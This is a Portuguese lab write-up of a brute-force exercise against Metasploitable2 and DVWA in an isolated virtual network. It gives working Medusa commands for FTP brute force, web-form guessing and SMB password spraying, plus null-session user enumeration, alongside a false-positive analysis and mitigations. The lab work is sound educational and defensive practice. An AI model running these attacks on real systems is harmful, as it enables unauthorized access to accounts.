# Desafio Prático: Força Bruta com Kali Linux e Medusa

**Autor:** Michel de Oliveira Matoski
**Data:** 20/12/2026

## 1. Descrição do Desafio

Implementar, documentar e compartilhar um projeto prático utilizando Kali Linux e a ferramenta Medusa, em conjunto com ambientes vulneráveis (Metasploitable2 e DVWA), para simular cenários de ataque de força bruta e exercitar medidas de prevenção.

Cenários exercitados:
- Força bruta em FTP
- Automação de tentativas em formulário web (DVWA)
- Password spraying em SMB com enumeração de usuários

---

## 2. Configuração do Ambiente

### 2.1 Topologia

- **VM 1 — Kali Linux** (atacante)
- **VM 2 — Metasploitable2** (alvo, com FTP, SMB e DVWA expostos)
- **Rede:** Host-only (`VirtualBox Host-Only Ethernet Adapter`), isolando o laboratório de qualquer rede externa

### 2.2 IPs utilizados

| Máquina | IP |
|---|---|
| Kali Linux | 192.168.56.102 |
| Metasploitable2 | 192.168.56.101 |

### 2.3 Problemas encontrados na configuração (documentados como parte do processo)

- **Adaptador em NAT por engano:** a VM do Metasploitable2 inicialmente recebeu IP `10.0.2.15` (faixa padrão do NAT do VirtualBox). Corrigido trocando o adaptador de rede para *"Rede Exclusiva do Hospedeiro (host-only)"*, apontando para a mesma rede usada pelo Kali.
- **Ausência de `dhclient` no Kali:** versões recentes do Kali não trazem o `dhclient` por padrão (usam NetworkManager). Resolvido com:
  ```bash
  nmcli device connect eth0
  ```
- **Tela "Starting up..." travada no boot do Metasploitable2:** comportamento esperado (tentativa de boot por rede/PXE antes de cair no disco); resolvido aguardando o timeout ou ajustando a ordem de boot em *Sistema → Placa-mãe*.

### 2.4 Teste de conectividade

```bash
ping -c 4 192.168.56.101
```
**Resultado:** `4 packets transmitted, 4 received, 0% packet loss` — conectividade confirmada entre as VMs.

> 📷 **[resultado do `ping -c 4 192.168.56.101`]**
![resultado ping](image.png)

### 2.5 Reconhecimento inicial (nmap)

```bash
nmap -sV 192.168.56.101
```

**Portas relevantes identificadas:**

| Porta | Serviço | Versão |
|---|---|---|
| 21/tcp | ftp | vsftpd 2.3.4 |
| 80/tcp | http | Apache httpd 2.2.8 (Ubuntu) |
| 139/tcp, 445/tcp | netbios-ssn | Samba smbd 3.X - 4.X |

> 📷 **[saída completa do `nmap -sV 192.168.56.101`]**
![saída nmap](image-1.png)

---

## 3. Cenário 1 — Força Bruta em FTP

### 3.1 Wordlists criadas

```bash
echo -e "msfadmin\nuser\nadmin\nroot" > users.txt
echo -e "123456\npassword\nmsfadmin\nadmin\ntoor" > passwords.txt
```

### 3.2 Comando executado

```bash
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ftp
```

### 3.3 Resultado

```
2026-12-20 12:58:17 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

**Tempo até o achado:** ~2 segundos (início às 12:58:15, achado às 12:58:17).

> 📷 **[saída do Medusa com `ACCOUNT FOUND` no FTP]**
![alt text](image-2.png)

### 3.4 Análise

Credencial padrão de fábrica do Metasploitable2 (`msfadmin:msfadmin`) exposta via FTP sem nenhuma política de bloqueio por tentativas, permitindo força bruta ilimitada e rápida.

---

## 4. Cenário 2 — Automação em Formulário Web (DVWA)

### 4.1 Reconhecimento do formulário

Acesso: `http://192.168.56.101/dvwa/login.php`
Credencial padrão usada para configurar o nível de segurança: `admin` / `password`, nível **Low**.

> 📷 **[tela de login do DVWA no navegador]**
![alt text](image-3.png)
Inspeção via DevTools (aba Network) revelou os campos do POST de login:
```
username=admin&password=teste123&Login=Login
```
Sem campo de token anti-CSRF (`user_token`) nessa versão do DVWA.

> 📷 **[DevTools → Network → aba Request/Form Data do login.php]**
![alt text](image-4.png)

Mensagem de falha confirmada no HTML de resposta:
```html
<div class="message">Login failed</div>
```

### 4.2 Primeira tentativa de comando

```bash
medusa -h 192.168.56.101 -u admin -P passwords.txt -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

### 4.3 Resultado inicial (suspeito)

```
2026-20-20 13:12:31 ACCOUNT FOUND: [web-form] Host: 192.168.56.101 User: admin Password: 123456 [SUCCESS]
```

A senha `123456` não é a credencial padrão conhecida do DVWA, o que motivou uma validação manual.

> 📷 **[saída do Medusa com o `ACCOUNT FOUND` suspeito]** 
![saída medusa](image-5.png)

### 4.4 Investigação — Falso Positivo

**Validação manual no navegador** com `admin` / `123456`: resultado = `Login failed`. A credencial reportada pelo Medusa **não é válida**.

> 📷 **[: tela do DVWA mostrando "Login failed" na tentativa manual]**
![teste maunal](image-4.png)

**Causa raiz identificada via curl:**

```bash
curl -s -i -d "username=admin&password=123456&Login=Login" http://192.168.56.101/dvwa/login.php
```

Resposta:
```
HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=862a827cba4d99a35af86ea8c37cdcee; path=/
Set-Cookie: security=high
Location: login.php
Content-Length: 0
```

> 📷 **[saída do `curl -s -i -d "..."` sem seguir redirect]**
![saída curl](image-6.png)
O POST de login retorna um **redirect vazio** (padrão *POST-redirect-GET*). A mensagem `Login failed` só aparece na página carregada *depois* do redirect — que o Medusa não segue por padrão. Como a string de falha nunca é encontrada na resposta direta do POST, o Medusa interpreta "ausência de falha" como sucesso, gerando falso positivo.

**Confirmação seguindo o redirect:**

```bash
curl -s -L -c cookies.txt "http://192.168.56.101/dvwa/login.php" \
  -d "username=admin&password=123456&Login=Login" | grep -i "login failed"
```

Resultado:
```html
<div class="message">Login failed</div>
```

Confirma a hipótese: com `-L` (seguindo o redirect), a mensagem de erro aparece normalmente.

> 📷 **[ saída do `curl -L` mostrando `<div class="message">Login failed</div>`]**
![saída curl](image-6.png)
### 4.5 Conclusão do cenário

O módulo `web-form` do Medusa não é confiável contra esse alvo específico, pois a aplicação usa o padrão *POST-redirect-GET* antes de exibir a mensagem de erro. Esse é um achado tão relevante quanto um ataque bem-sucedido: **demonstra a necessidade de validação manual de resultados automatizados**, já que ferramentas de força bruta podem gerar falsos positivos quando a aplicação alvo tem esse tipo de comportamento.

---

## 5. Cenário 3 — Password Spraying e Enumeração em SMB

### 5.1 Enumeração de usuários (reconhecimento)

```bash
enum4linux -a 192.168.56.101
```

**Achado crítico — Null Session habilitada:**
```
[+] Enumerating users using SID ... and logon username '', password ''
```
O servidor permitiu enumeração completa de usuários **sem nenhuma autenticação** (sessão nula), via RID cycling.

**Usuários enumerados (selecionados para wordlist):**
```
Administrator, root, daemon, bin, sys, sync, games, man, lp, mail
```

> 📷 **[Inserir print: saída do `enum4linux -a` mostrando a sessão nula e a lista de usuários via RID cycling]**
![alt text](image-7.png)
```bash
cat << 'EOF' > smb_users.txt
Administrator
root
daemon
bin
sys
sync
games
man
lp
mail
EOF
```

### 5.2 Password Spraying — Rodada 1

```bash
medusa -h 192.168.56.101 -U smb_users.txt -p "msfadmin" -M smbnt
```

**Resultado:** nenhuma credencial encontrada (10 usuários testados, nenhum `ACCOUNT FOUND`).

> 📷 **[Inserir print: saída do Medusa — rodada 1 do password spraying (senha única `msfadmin`)]**

### 5.3 Password Spraying — Rodada 2 (múltiplas senhas)

```bash
echo -e "toor\n123456\nroot\npassword\ntoor123" > smb_passwords.txt
medusa -h 192.168.56.101 -U smb_users.txt -P smb_passwords.txt -M smbnt
```

**Resultado:** 50 combinações testadas (10 usuários × 5 senhas), nenhuma credencial válida encontrada.

> 📷 **[Inserir print: saída do Medusa — rodada 2 do password spraying (múltiplas senhas)]**
![saída medusa](image-8.png)
![saída medusa](image-9.png)
![saída medusa](image-10.png)

### 5.4 Análise

Resultado negativo válido: as contas testadas são majoritariamente contas de serviço do sistema Unix (`daemon`, `bin`, `sys`, `lp`, `mail`), que normalmente não possuem senha de login interativo configurada. O achado relevante desse cenário não foi uma senha comprometida, e sim a **vulnerabilidade de Null Session**, que permite reconhecimento completo da base de usuários sem qualquer credencial.

---

## 6. Resumo dos Resultados

| Cenário | Ferramenta | Resultado | Criticidade |
|---|---|---|---|
| Força bruta FTP | Medusa | Credencial válida encontrada: `msfadmin:msfadmin` | Alta — credencial padrão ativa |
| Automação DVWA (web-form) | Medusa + curl | Falso positivo identificado; sem comprometimento real | Média — limitação de ferramenta, não da aplicação |
| Enumeração SMB (Null Session) | enum4linux | Lista completa de usuários obtida sem autenticação | Crítica — reconhecimento sem credenciais |
| Password Spraying SMB | Medusa | Nenhuma credencial válida encontrada | Baixa — resultado negativo válido |

---

## 7. Recomendações de Mitigação

### FTP
- Desabilitar login anônimo e trocar credenciais padrão de fábrica
- Migrar para SFTP/FTPS (tráfego cifrado)
- Implementar bloqueio por tentativas (ex: fail2ban)

### Aplicação Web (DVWA/genérico)
- Rate limiting e bloqueio de conta após N tentativas falhas
- CAPTCHA em formulários de login
- Autenticação multifator (MFA)
- Garantir que mensagens de erro sejam consistentes e não dependam de comportamento de redirect que possa mascarar falhas de automação (relevante para times de segurança validarem suas próprias ferramentas)

### SMB
- Desabilitar SMBv1
- Desabilitar sessões nulas (`RestrictAnonymous` / configuração equivalente no Samba, restringindo `null session shares`)
- Política de senha forte e bloqueio de conta por tentativas
- Segmentação de rede para limitar exposição do serviço

### Geral
- Monitoramento de logs com IDS/SIEM para detectar padrões de força bruta e password spraying
- Alertas automáticos para múltiplas tentativas de autenticação falhas em curto intervalo

---

## 8. Conclusão

O desafio permitiu explorar tanto o lado ofensivo (execução de ataques de força bruta e spraying com Medusa) quanto a criticidade da validação de resultados — destacando-se o caso do falso positivo no DVWA, que exigiu investigação com `curl` para confirmar a causa raiz (comportamento *POST-redirect-GET*). Também foi identificada uma vulnerabilidade real e crítica (Null Session no SMB), independente do sucesso dos ataques de senha propriamente ditos, reforçando que reconhecimento e enumeração são etapas tão importantes quanto os ataques de força bruta em si.
